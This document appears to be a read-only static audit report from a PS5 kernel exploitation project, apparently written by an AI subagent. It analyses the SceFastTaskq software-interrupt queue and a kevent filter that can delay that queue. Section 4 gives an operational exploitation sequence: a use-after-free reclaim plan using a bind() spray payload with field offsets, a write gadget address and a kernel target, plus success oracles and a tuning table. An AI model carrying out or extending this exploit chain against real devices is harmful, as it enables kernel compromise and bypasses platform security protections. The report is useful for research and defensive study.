# Subagent audit — holding the `SceFastTaskq` worker (14.00)

Status: **read-only static audit.** No exploit file changed, no commit, no console run.
Target: PS5 retail 14.00, `dump/kernel_1400/kernel_1400.elf` (build `Sep  9 2026`,
text base `0xffffffff80210000`; file offset = `VA - 0xffffffff80200000` for the RX
segment). All VAs below are unslid.

Inputs: `research/subagent_evfilt_single_kevent.md`,
`research/subagent_evfilt_reclaim_discrepancy.md`,
`research/subagent_evfilt_dump_probe.md`,
`research/subagent_uaf_network.md`, `research/hardware_results.md`,
`dump/ghidra_out/**`, `research/scratch/tmpopencode/decomp1400/**`.

Tags: **PROVEN** = re-derived here from dump bytes; **INFERRED** = follows from the
code but needs a run; **HYPOTHESIS** = plausible, not established.

---

## 0. Short verdict

**There is no infinite/blocking hold reachable from WebContent, and no independent
taskqueue bug. But there is a deterministic, tunable *duration* hold in the same
queue: Sony `EVFILT -12` is a "watch a user memory value" filter whose timer task
(HPET poll) is enqueued onto the *same* `SceFastTaskq` as the `EVFILT -15` expiry
task, and whose run time is linear in a global, attacker-controlled list length
(`0xffffffff830a9260`).**

The decisive instructions:

```
8051d334  mov rdi,[0xffffffff83783970]   ; SceFastTaskq (same queue as -15)
8051d33b  lea rsi,[0xffffffff830a92b0]   ; static poll task
8051d343  jmp taskqueue_enqueue          ; 0xffffffff806f3410
8051d24c  mov r14,[0xffffffff830a9260]   ; global -12 node list head
8051d28f  ...  loop over every node, reading a direct-map user pointer and
8051d2ec/8051d304  taking the knote kqueue lock + knote_activate()
```

Because `SceFastTaskq` is drained by a **single swi handler** (one `swi_add`, one
serialized context), a poll task with N firing `-12` knotes keeps every `-15`
victim task queued behind it for the full walk. N is limited only by kernel
memory and the 16 KiB-wire granularity (up to 16384 distinct idents per wired
page). A 100k-node list is ~10 ms of worker time; 1M nodes is ~0.1 s. This turns
the "single `kevent` vs. fast worker" race into a controlled window.

Two structural limits must be stated up front:

1. **It is a delay, not an infinite hold.** The poll task always returns.
2. **An swi handler runs at interrupt-thread priority, so if it lands on the CPU
   of the helper that is doing the delete+bind, that helper is preempted for the
   whole hold and its per-CPU reclaim is lost.** The mitigation is several
   independent helper threads (one per CPU), each owning a disjoint 48-victim
   group; the single poll can only preempt one of them. `cpuset_setaffinity` is
   a no-op from WebContent and `rtprio` is `EINVAL`, so this is scheduling luck,
   not pinning.

---

## 1. `SceFastTaskq` map (Q1)

### 1.1 Creation and identity (PROVEN)

`SceFastTaskq` is created once at boot by the SYSINIT at `0xffffffff806f4910`:

```
806f4918  lea rdi,[0xffffffff81547b65]   ; "fast"
806f491f  lea rdx,[0xffffffff8046a7f8]   ; enqueue callback (thunk -> 806f4700)
806f4926  mov esi,2                      ; M_WAITOK
806f492b  mov r8d,1
806f4931  xor ecx,ecx                    ; context = NULL
806f4933  call 0xffffffff806f31d0        ; taskqueue_create
806f4938  mov [0xffffffff83783970],rax   ; <-- SceFastTaskq global
806f493f  lea rax,[0xffffffff83783978]   ; &swi cookie
806f4946  lea rsi,[0xffffffff815a6df0]   ; "SceFastTaskq"
806f494d  lea rdx,[0xffffffff8046a840]   ; swi handler thunk -> 806f4980
806f4954  mov r8d,5                      ; prio
806f495a  mov r9d,0x200                  ; flags
806f4960  xor edi,edi                    ; eventp = NULL
806f4962  xor ecx,ecx                    ; arg = NULL
806f4964  mov [rsp],rax                  ; cookiep
806f4968  call 0xffffffff8098d770        ; swi_add()
```

`0x8098d770` is the Sony `swi_add()`-style constructor: `(eventp, name,
handler, arg, prio, flags, cookiep)`. It allocates the interrupt-event context
when `eventp == NULL`, and stores the cookie at the out pointer. The handler
signature and the fact that the handler runs one pass per scheduling (rather
than looping) are what identify it as a software interrupt, not a kthread.
The enqueue callback:

```
806f4700  mov rdi,[0xffffffff83783978]   ; swi cookie
806f470b  xor esi,esi
806f470e  jmp 0xffffffff8098d920         ; swi_sched()
```

So the fast queue is **not a kthread pool**. It is one software-interrupt
handler, serialized by the intr_event/ithread machinery. (By contrast,
`0x806f48b0` and `0x8051d0f0` create real kthreads — "thread taskq" and
"kqueue_ctx taskq" — via `0x806f4280`; those are separate queues, globals
`0xffffffff83783968` and `0xffffffff830a9258`.)

Handler entry:

```
8046a840  jmp 806f4980
806f4980  cmp byte [0xffffffff83783998],0
806f4987  jne 806f49a5
806f4989  ... call 0xffffffff80b34e90(0,0,0x21000000,0)   ; one-time setup
806f499d  mov byte [0xffffffff83783998],1
806f49a5  mov rdi,[0xffffffff83783970]   ; SceFastTaskq
806f49ac  jmp 0xffffffff806f37f0         ; taskqueue_run()
```

`0x806f37f0` locks `tq+0x50`, calls `0x806f3860` (the run loop), unlocks. The run
loop drains **all** queued tasks in one handler invocation, locking/unlocking the
queue around each task function:

```
806f38d5  mov r13,[r14]        ; task = tq->head
806f38d8  mov rax,[r13]        ; task->ta_link.next
806f38dc  mov [r14],rax        ; STAILQ_REMOVE_HEAD
806f38e8  movzx eax,[r13+8]    ; ta_pending
806f38ed  mov [r13+8],0        ; clear pending
806f390b  call mtx_unlock(tq+0x50)
806f392e  mov r14,[r13+0x10]   ; ta_func
806f395e  ... CFI set [0x804720D0,0x80472928]
806f396a  mov rdi,[r13+0x18]   ; ta_context
806f396e  mov esi,[rbp-0x54]   ; pending
806f397a  call r14             ; ta_func(ta_context, pending)
806f39d6  call mtx_lock(tq+0x50)
806f39db  call 0xffffffff80e2f2a0(task)   ; Sony task-handle hash release
```

The handler is single-context: while one task function runs, other tasks can be
inserted (the queue mutex is dropped), but none can be executed until the
function returns and the handler finishes its pass.

### 1.2 Queue ordering (PROVEN)

`taskqueue_enqueue` `0x806f3410` locks `tq+0x50` and calls
`taskqueue_enqueue_locked` `0x806f3460`:

* `ta_pending` (u16 at `task+8`) is checked first: if nonzero it is incremented
  (saturating at `0xffff`) and the task is **not** linked again;
* otherwise the task is inserted into a singly linked list sorted by
  `ta_priority` (u16 at `task+0xa`) in **descending** order
  (`cmp [tail+0xa],cx; jae append`, `cmp [head+0xa],cx; jae prepend`);
* for equal priority the tail test is `jae`, so it **appends -> FIFO**.

All `EVFILT -15` hooks and the `-12` poll task have `ta_pending=ta_priority=0`
(the -15 attach executes `mov dword [hook+0x50],0` at `0x8051f86d`). The queue is
therefore FIFO for our objects: victims enqueued while a poll is *running* are
behind it, not ahead.

### 1.3 Every store/read of `0xffffffff83783970` (PROVEN)

Stores: only `0x806f4938` (boot init). Readers (`mov rdi,[0x83783970]`):

| site | what is enqueued | reachability |
|---|---|---|
| `0x8051f964` | `hook+0x48` (-15 expiry one-shot) | **kevent, from WebContent** |
| `0x8051d334` | static `0x830a92b0` (HPET kqueue poll) | **kevent `-12`, from WebContent** |
| `0x8053b044` | `obj+0x41190` (large Sony object, task fn `0x80472160`) | Sony workqueue init `0x8053a820`; not WebContent |
| `0x805b6fdd` | static `0x8370f288`, fn `0x805b7040` (trace/sched) | via `0x80e5d577`; not WebContent |
| `0x80604a52` | static `0x837349c0` (ATA/AHCI ISR, `in/out`) | hardware |
| `0x80604c0d` | `0x837349c0` via `0x806f3e20` (timeout enqueue) | hardware |
| `0x80604eda` | `0x837349c0` via `0x806f3e20` | hardware |
| `0x8092973c` | `obj+0xe58` | driver |
| `0x809d1c92` | static `0x83c74950` | sched/clock |
| `0x809d1e50` | static `0x83c74930` | sched/clock |
| `0x80a17ee9` | caller-supplied `rsi` then `callout_done` | callout wrapper |
| `0x80cb4a87` | caller-supplied task (thunk `0x8046e3b8` -> `0x80cb4a80`) | Sony workqueue `0x80cb4740` |
| `0x80d02b26` | static `0x83f036c0` | perf counters |
| `0x80d032d0` | `obj+0x470` | perf counters |
| `0x80d0a26e` | `obj+0x98` | perf counters |
| `0x80e5d392` | static `0x84030578` | trace/log |

Also `0x806f49a5` (the run wrapper) reads it. The only **user-shaped, long,
attacker-controlled** task in this list is the `-12` poll. No user-reachable fast
task contains `msleep`/`cv_wait`/`mtx_sleep` (Q2a). The trace/sched tasks are
short flushes; the ATA tasks are hardware-only.

### 1.4 Pinning / priority (Q2b, PROVEN negative)

* `cpuset_setaffinity` returns 0 but **does not change the mask** (probe117;
  `research/hardware_results.md`, `research/prolapse_build.md`).
* `rtprio_thread` REALTIME/NORMAL is `EINVAL` (probe119).
* `thr_suspend_ucontext` targets a user thread's ucontext at a user AST
  boundary (`0x80641810`); it cannot suspend a kernel swi/ithread.
* The swi handler is woken by `swi_sched` from whichever CPU enqueued/called it
  (HPET ISR for the poll), and runs at interrupt-thread priority on that CPU.
  There is no user control over it.

So the "pin/starve the worker" family is closed.

### 1.5 Queue lock / drain primitives (Q2c, PROVEN negative)

`taskqueue_drain`, `taskqueue_block`, `taskqueue_cancel` are not exposed by any
syscall. The fast queue's mutex `tq+0x50` is only taken inside
enqueue/run/dequeue and is never held across a sleep by user-reachable code. The
kqueue mutex `kq+0x18` is initialized at `0x8051b2f5` with
`mtx_init(kq+0x18,"kqueue",0,0x10)`; but every path that takes it releases it
around `msleep` (`kqueue_scan`) and around `f_detach` (`0x8051e136` unlock ->
`0x8051e194` `f_detach`), so the `-12` poll's
`mtx_lock(kq+0x18)` cannot be held hostage by a user thread. (Whether the
`opts=0x10` makes it a spin or sleep mutex does not change that.)

---

## 2. The deterministic hold: `EVFILT -12` global user-value poll

### 2.1 The filter (PROVEN, new finding)

`sysfilt_ops` `0xffffffff81cd98d0` is 34 x `{fops, refcnt}` (0x10 bytes/entry).
Entry 11 (`0xffffffff81cd9980`) -> fops `0xffffffff81cd9ba8`, i.e.
**filter `-12`** (`kqueue_register` indexes `~filter`; the range check at
`0x8051a8f6` accepts `-33..0`). Entry 14 is the known `-15` fops at
`0xffffffff81cd9bd0`.

```
fops -12 @ 81cd9ba8:
  +0x00 f_isfd      = 0
  +0x08 f_attach    = 804652f8 -> 8051f480
  +0x10 f_detach    = 80469ac0 -> 8051f5b0
  +0x18 f_event     = 804776f0 -> 8051d380
  +0x30 flags       = 0
```

`f_attach` (`0x8051f480`, Ghidra `dump/tmp_audit/out/ffffffff8051f480.c`):

```
puVar2 = malloc(0x20, type 0x81cd96b0, M_WAITOK);
uVar5  = kn->kevent.ident & ~0x3fff;              ; 16 KiB-base of a USER VA
iVar1  = vm_map_wire(curproc->vmspace, uVar5, uVar5+0x4000, 0);
if (iVar1) { free(puVar2); return iVar1; }
kn->kn_hook = puVar2;                              ; node
lock(&kctx_mtx 0x830a92a8);
puVar2[2] = kn;                                    ; node->knote
puVar2[3] = 0xffff800000000000 + pmap_extract(pmap, kn->ident) + tag;
puVar2[0] = 0;                                     ; next
puVar2[1] = kctx_list_tail; *kctx_list_tail = puVar2; kctx_list_tail = puVar2;
start_poll_timer_if_needed();
unlock(&kctx_mtx);
```

So `ident` is a **user virtual address** (must be `<= 0x7fffffff`; mapped and
16 KiB-wire-able in the calling process). `data` becomes the comparison value.
`kqueue_register` stores `kev.fflags` at `kn+0x54` and `kev.data` at `kn+0x58`.
The comparison (`0x8051d380`, and copied in the poll loop `0x8051d29e..0x8051d2dc`):

```
v = (fflags & 8) ? *(u64*)dirmap_ptr : (s64)(s32)*(u32*)dirmap_ptr;
hit = 0;
if (fflags & 2) hit = (v < data);
if (fflags & 1) hit = (v == data) ? 1 : hit;
if (fflags & 4) hit = !hit;
return hit;                    ; nonzero => event
```

Useful encodings: `fflags=2,data=INT32_MAX` always hits for a zero/positive
page; `fflags=0` never hits (cheap walk); `fflags=1,data=X` hits only on
equality.

`f_detach` `0x8051f5b0` unlinks the node, stops the poll timer if the list became
empty, unwires the range, and frees the node. It is serialized against the poll
by `0x830a92a8`.

### 2.2 The poll task (PROVEN)

`0x8051f6f0` compares `(list != NULL)` with a cached flag `0x830a92e4` and
calls `0x80e674b0(timer@0x830a92d0, 0, 0x346dc)` to start / `0x80e67560` to
stop a periodic Sony timer. Its callback is the thunk `0x8046daa0 ->
0x8051d330`, which is exactly the `taskqueue_enqueue(fast, 0x830a92b0)` above.
The task's `ta_func` is `0x80472110 -> 0x8051d230` (SYSINIT `0x8051d150`). The
poll task:

```
8051d24c  r14 = [0x830a9260]            ; head
8051d28f  rbx = [r14+0x10]              ; knote
8051d293  rcx = [rbx+0x70]              ; -12 node
8051d29a  rcx = [rcx+0x18]              ; direct-map pointer to user value
          ... compare (above) ...
8051d2de  lock(kq+0x18)                 ; only if the node hits
8051d2f1  status = [knote+0x50]
8051d2f9  [knote+0x50] = status|KN_ACTIVE
8051d2fe  test status,6; jne unlock/skip
8051d304  call knote_activate(knote)     ; queues the event on the kqueue
8051d270  unlock(kq+0x18)
8051d283  r14 = [r14]                   ; next
```

The loop holds the global `kctx_mtx 0x830a92a8` for the whole walk. The
per-knote `kq+0x18` lock is taken only for hitting nodes; whatever its mutex
class (`mtx_init(...,"kqueue",0,0x10)`), nothing user-reachable holds it across
a sleep, so this is a pure CPU-time cost. `knote_activate` additionally
enqueues the per-kqueue task (`kq+0xd0`, fn `0x80472118 -> 0x8051d3d0`) onto the
separate `kqueue_ctx` queue `0x830a9258` (coalesced per kq by `ta_pending`).

The walk is finite by construction: it follows the `next` field of a bounded
TAILQ whose links are written only by `0x8051f480`/`0x8051f5b0` under
`0x830a92a8`, and a node is unlinked before it is freed. There is no
attacker-controlled `next` and therefore no cycle or infinite stall. This is the
exact structural reason an *unbounded* hold does not exist on this path.

### 2.3 Why this is a hold (PROVEN consequence)

The HPET callback enqueues the **same** static task `0x830a92b0` onto
`SceFastTaskq`. One task instance is long (N nodes). While the swi handler is
inside it, no other fast-queue task can run; the queue mutex is dropped, so
enqueues (the -15 expiry from the timer-wheel thread) still succeed and land
behind it in FIFO order. The handler then drains them in the same invocation
after the poll returns. This is exactly the deterministic delay needed between
"victim task queued" and "victim task executed".

Sizing (INFERRED, needs a run): a hitting node costs one `kq+0x18` lock/unlock
plus `knote_activate` (~50-150 ns on a hot cache line). 100k nodes ~ 5-15 ms;
1M nodes ~ 0.05-0.15 s. Nodes are cheap in memory (0x80 knote + 0x20 node); the
16 KiB wire is per *page*, not per knote, so up to 16384 distinct idents share
one wired page (idents `base .. base+0x3fff`). 25 pages = ~100k nodes and
~400 KiB wired.

---

## 3. Taskqueue-bug check (Q3) — negative

I re-read `0x806f3410` / `0x806f3460` / `0x806f3860` line by line.

* **`ta_pending`**: read/cleared under `tq+0x50`; enqueue increments/coalesces
  under the same lock. No lost update, no overflow (saturates at 0xffff).
* **Duplicate insert**: there is no duplicate-pointer scan; correctness relies
  on `ta_pending != 0`. A task can only have `ta_pending == 0` while off-queue
  or while its function is executing; both states are reached only under the
  queue lock. No double-insert window.
* **Dequeue**: `ta_link.next` is not cleared, which is required by the
  busy-list bookkeeping. The busy list is a stack object (`tb`) plus
  `tq+0x30`; it only uses the task pointer, never dereferences it.
* **Post-call**: `0x80e2f2a0(task)` only hashes the pointer value
  (`hash = (p>>8)^p & 0xff`, locks `0x8402c330 + hash*0x28 + 0x20`), so a freed
  `hook+0x48` is safe there.
* **No cancel on free**: the `-15` `f_detach` (`0x8051f8c0`) calls
  `callout_stop` (`0x80cece10`, wheel only) and `free(hook)` (`0x8051f940`);
  it never touches `taskqueue`. This is the known UAF, not a new bug.
* Re-adding an existing `-15` ident updates the knote and does not re-attach
  (`kqueue_register` found-knote path); the `-15` fops have no `f_touch`
  (`0x81cd9bd0+0x20 = 0`), so there is no second callout/task enqueue.

No deterministic taskqueue UAF independent of the known `-15` free was found.
There is also no separate `-12` wiring bug: the attach passes `flags=0` (not
`VM_MAP_WIRE_USER`), and FreeBSD 11.4 `vm_map_wire_nested` (present verbatim in
`research/.tmp_decomp/11.4/vm_map.c:2696-2760`) takes the
`else if (!user_wire ...) entry->wired_count++` branch for every re-wire of an
already-wired entry, and `vm_map_unwire` decrements it symmetrically. So
repeated attaches to the same page are refcounted, not a stale-pointer bug.

---

## 4. Exploitation sequence with the hold (Q4)

The existing `-15` delete/allocator/reclaim facts are unchanged
(`research/subagent_evfilt_single_kevent.md` §2, §7). The hold replaces the
unreliable decoy backlog.

### 4.1 Hold construction (one-time, before the trigger)

Use two kqueues: `kqS` holds only the sentinel (so the main thread's scan never
contends with the bulk walk), and `kqP` holds the bulk. Use a 16 KiB-aligned user
region `P[0..M*0x4000)`, initially filled with `0xff`.

```
sentinel:  kqS, ident P+0,   filter -12, EV_ADD, fflags=1 (EQ), data=0
            (first global node => list head; fires at the START of every poll)
bulk i:    kqP, ident P+q,   filter -12, EV_ADD, fflags=1 (EQ), data=0
            q = 4, 8, 12, ... across M pages (16384 idents/page)
wire cost: M * 16 KiB;  nodes: ~M * 16384
```

The global list is insertion-ordered, so the sentinel is node 0 as long as no
other `-12` node exists (INFERRED: true on a fresh sandbox). After node 0 the
poll only takes `kqP`'s lock, freeing `kqS` for the blocking `kevent`.

EQ is used (not LT) so that the `0xff` fill makes *every* node false during the
slow arm; polls then do the cheap no-hit walk and queue nothing.

Address selection: `ident <= 0x7fffffff` is enforced by `kqueue_register`
(`0x8051a9e0`), so `P` must be below 2 GiB. Reserve it with `mmap(NULL, M*0x4000,
PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON, -1, 0)` (the kernel will pick a low
free hole) rather than MAP_FIXED over the executable.

* Fill all M pages with `0xff` before arming; the sentinel and bulk conditions
  are all false, so polls during the arm are cheap and do not queue events.
* Arm the sentinel first, then the bulk (`kevent` batches of 8; ~M*16384/8
  syscalls; the per-kqueue non-fd hash is 64 buckets, so the duplicate scan is
  O(n^2/64) — budget ~0.3-2 s for 100k-250k nodes).
* When ready: `memset(P, 0, M*0x4000)` (0 == 0 makes the sentinel and all bulk
  conditions true), then immediately block in
  `kevent(kqS, NULL, 0, &ev, 1, &ts_timeout_1s)`.
* The next poll starts, hits the sentinel at node 0, queues an event; the
  blocked `kevent` returns **at the start of a poll** with `N-1` bulk nodes
  still to walk. That return is the "hold acquired" signal. (If a poll had
  already passed node 0 between `memset` and `kevent`, the event is queued and
  `kevent` returns immediately, still during that poll.)

The reason the whole region is `0xff` until the final `memset`, rather than
arming the sentinel "live", is that the bulk arm takes seconds: a live sentinel
would queue an event on every poll during the arm, and the later blocking
`kevent` would return immediately on a stale event instead of the poll that
matters.

### 4.2 Trigger (parallel helpers)

Thread budget is ~4; use the main thread plus 3 helpers (`H0..H2`) and split 144
victims into 3 disjoint groups of 48 (`0x7000+`). Each helper owns its group
because the allocator is per-CPU (K≈48 is the known-good reclaim size). The
helpers spin on a shared atomic "go" word; the main thread sets it immediately
after the sentinel `kevent` returns (the same word can carry a coarse timestamp
so the helpers start together).

At the sentinel return (hold acquired), each helper `Hg`, in parallel:

```
1. arm 48 victims on kqV: filter -15, EV_ADD|EV_ONESHOT|EV_DISABLE,
   data = &tsPast                      ; hooks malloc'd on Hg's CPU
2. spin ~300-500 us                    ; let the wheel thread fire + enqueue
3. kevent(kqV, delCh_g, 48, 0,0,0)     ; EV_DELETE only, 48 entries, 6 batches
4. bind(bsock, sa, 120) x 192          ; same thread, no sleep, payload:
     +0x00 sa_len/AF   (getsockaddr overwrites byte 0; set +1=2 AF_INET)
     +0x48 u64 0       ta_link.next = 0  (truncates the stale queue; safe)
     +0x50 u16 0x100   ta_pending (becomes the esi value for write32)
     +0x58 u64 THUNK   0xffffffff80472868 + slide -> 0x80e30f60 mov [rdi],esi; ret
     +0x60 u64 TARGET  0xffffffff83b60428 + slide (maxfilesperproc)
5. store 1 to a shared atomic "done" word, then park (no syscall allocations)
```

Do **not** use `sendto(marker)` after the bind spray here: a `sendto`/`write`
sockaddr or mbuf allocation can be class 3 and would pop/reuse one of the
just-freed victim chunks, overwriting the payload with unrelated bytes. Use an
ordinary shared-memory atomic for the helper-done signal.

The three helpers give three independent chances: the single poll can preempt
only one CPU. Groups whose helper completes steps 3-4 have their victim hooks in
that CPU's `cache[1]` carrying the payload when the worker finally runs the
tasks.

### 4.3 After the poll

The handler drains the remaining queue. For each reclaimed victim hook it reads
`ta_func = 0x80472868` (CFI-valid) and `ta_context = TARGET`, and calls
`write32(TARGET, 0x100)`. The `TA_LINK.next = 0` truncation stops the list after
the first reclaimed node. That is harmless for the trigger, but note it can also
detach the static poll task (or any later task) from the queue head if it was
appended after the truncated tail; the hold is therefore **single-shot** per
truncation. For repeated runs, re-arm the `-12` list or use one fresh `kqS`/`kqP`
pair per attempt.

### 4.4 Safe oracle

Two safe, non-fatal oracles, in order:

**(A) Count oracle (no slide, no write).** Instead of step 4's bind spray, append
48 fresh `-15` primers `0x9000+` (`EV_ADD|EV_ONESHOT`, `data=&tsFuture=99s`) to
the same delete changelist (all deletes first, then adds; no `EV_RECEIPT`). The
freed hooks are reclaimed by the new hooks, and the stale task activates the new
primer knote long before its 99 s timer. After the poll ends:
`kevent(kqV, NULL, 0, evbuf, 48, &tsZero)` -> count `>= ~20` with idents
`0x9000..0x902f` is a hit. `0` is now a real miss (the worker was held), not a
timing artefact.

**(B) Write oracle.** `poll(pbig, 0x401, 0)` before and after: a post-trigger
`-1/errno 22` means `maxfilesperproc` was overwritten with 0x100. A baseline
`0/0` and a post `EINVAL` is unambiguous. (`poll(129)` is not; use `0x401`.)

### 4.5 Failure modes / tuning

| symptom | cause | fix |
|---|---|---|
| sentinel `kevent` times out | list never reached / timer stopped | keep at least one `-12` node attached; re-arm |
| count 0, no panic | helper on poll CPU preempted before binds; allocator did not dump | more helpers/groups; larger K per helper; larger N |
| bind write misses | helpers migrated between free and malloc | larger N (more slack); retry; more groups |
| panic | a stale task reached a knote whose `kn_hook == 0` (EV_ADD primer not yet attached), or an *enabled* victim got re-queued and double-dropped | keep victims `EV_DISABLE`; order all deletes before all adds; ensure the hold covers the add phase |
| hold too short | N too small | add pages (16384 nodes each) |

The timer period (`0x346dc` passed to `0x80e674b0`) is unit-unknown statically;
measure the sentinel wait on hardware.

---

## 5. PROVEN vs INFERRED

PROVEN:
1. `SceFastTaskq` = queue `0x83783970`, created once at `0x806f4910`, drained by
   one `swi_add` handler `0x806f4980 -> 0x806f37f0 -> 0x806f3860`; enqueue
   callback `0x806f4700` calls `swi_sched 0x8098d920`.
2. Queue is a descending-priority singly linked list; equal priority is FIFO;
   `ta_pending` is the only duplicate guard, all under `tq+0x50`.
3. The `-15` expiry enqueues `hook+0x48` to `0x83783970` at `0x8051f964`.
4. Filter `-12` (sysfilt index 11) attach/detach/event are
   `0x8051f480`/`0x8051f5b0`/`0x8051d380`; it mallocs a 0x20 node, wires a
   16 KiB user range, stores a direct-map pointer to the watched value, and
   inserts the node into the global TAILQ `0x830a9260`.
5. The HPET callback `0x8051d330` enqueues the static task `0x830a92b0` to
   `0x83783970`; the task `0x8051d230` walks the global list under
   `0x830a92a8`, taking each hitting knote's `kq+0x18` and calling
   `knote_activate`.
6. No user-reachable fast task other than the `-12` poll is long; no
   `msleep`/`cv_wait` in any of them.
7. `cpuset_setaffinity`/`rtprio` cannot pin or raise the worker; no
   `taskqueue_drain`/`block` syscall; `kq+0x18` is never held across a sleep by
   user code.
8. No independent taskqueue bug (pending/insert/dequeue/busy-list reviewed).
9. Repeated `vm_map_wire` of an already-wired 16 KiB entry increments
   `wired_count` and returns success (the attach passes `flags=0`, so
   `user_wire` is false and the 11.4 `else if (!user_wire ...) wired_count++`
   branch is taken); detach decrements symmetrically. Hence 16384 knotes per
   wired page are attachable.

INFERRED (needs a run):
1. Per-node poll cost ~50-150 ns; 100k nodes is a multi-ms hold.
2. The swi handler is single-instance across CPUs (FreeBSD intr_event
   semantics); if Sony made it per-CPU the hold would be weaker.
3. The 3-helper split gives at least one non-preempted group per run.
4. HPET period is small enough that the sentinel wait is tolerable.
5. `wired_count` magnitudes up to ~16000 on one map entry do not trip a Sony
   sanity limit.

---

## Appendix — addresses

| VA | role |
|---:|---|
| `0xffffffff806f3410` | `taskqueue_enqueue` |
| `0xffffffff806f3460` | enqueue_locked (priority insert, `ta_pending`) |
| `0xffffffff806f37f0` | `taskqueue_run` wrapper |
| `0xffffffff806f3860` | run loop (dequeue, CFI check, call, post-call) |
| `0xffffffff806f4700` | fast enqueue callback -> `swi_sched` |
| `0xffffffff806f4910` | `SceFastTaskq` swi init |
| `0xffffffff806f4980` | fast swi handler -> `taskqueue_run` |
| `0xffffffff83783970` | `SceFastTaskq` global |
| `0xffffffff83783978` | fast swi cookie |
| `0xffffffff8051f964` | `-15` expiry `taskqueue_enqueue(hook+0x48)` |
| `0xffffffff8051d330` | HPET callback: enqueue static poll task |
| `0xffffffff830a92b0` | static poll task (`ta_func 0x80472110`) |
| `0xffffffff8051d230` | poll task body (global list walk) |
| `0xffffffff830a9260` | `-12` global list head |
| `0xffffffff830a9268` | `-12` global list tail (`tqh_last`) |
| `0xffffffff830a92a8` | `-12` global mutex |
| `0xffffffff830a92d0` | HPET poll timer object |
| `0xffffffff830a92e4` | poll-timer-running flag |
| `0xffffffff8051f480` | `-12` attach |
| `0xffffffff8051f5b0` | `-12` detach |
| `0xffffffff8051d380` | `-12` event (compare) |
| `0xffffffff804d6e50` | `vm_map_wire` (flags=0) |
| `0xffffffff804d69b0` | `vm_map_unwire` |
| `0xffffffff80aecd90` | `pmap_extract` -> direct-map VA |
| `0xffffffff8051f6f0` | start/stop HPET poll timer |
| `0xffffffff80e674b0` | timer start (period `0x346dc`) |
| `0xffffffff80e67560` | timer stop |
| `0xffffffff81cd98d0` | `sysfilt_ops[34]` |
| `0xffffffff81cd9980` | sysfilt entry 11 (filter `-12`) |
| `0xffffffff81cd9ba8` | `-12` filterops |
| `0xffffffff81cd9bd0` | `-15` filterops |
| `0xffffffff81cd96b0` | `-12` node malloc type |
| `0xffffffff830a9258` | `kqueue_ctx` taskqueue |
| `0xffffffff830a9288` | `kqueue_ctx` global lock |

*End of report. Read-only audit; no exploit, console, or repository changes.*
